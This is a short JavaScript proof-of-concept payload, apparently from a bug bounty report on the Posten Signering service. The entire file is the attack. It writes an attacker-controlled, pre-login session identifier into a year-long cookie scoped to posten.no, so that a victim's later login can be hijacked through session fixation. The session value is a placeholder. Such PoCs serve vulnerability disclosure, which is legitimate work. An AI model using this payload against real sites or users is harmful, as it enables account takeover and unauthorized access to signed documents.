// PoC payload - Posten Signering session fixation delivery (Intigriti POSTENBRINGAS-PO9RQKWI)
// Writes an attacker-held, pre-login session identifier as a persistent *.posten.no cookie.
var ID = "PLACEHOLDER";
document.cookie = "SIGNATURE_SESSION=" + ID +
  ";domain=posten.no;path=/;max-age=31536000;secure";
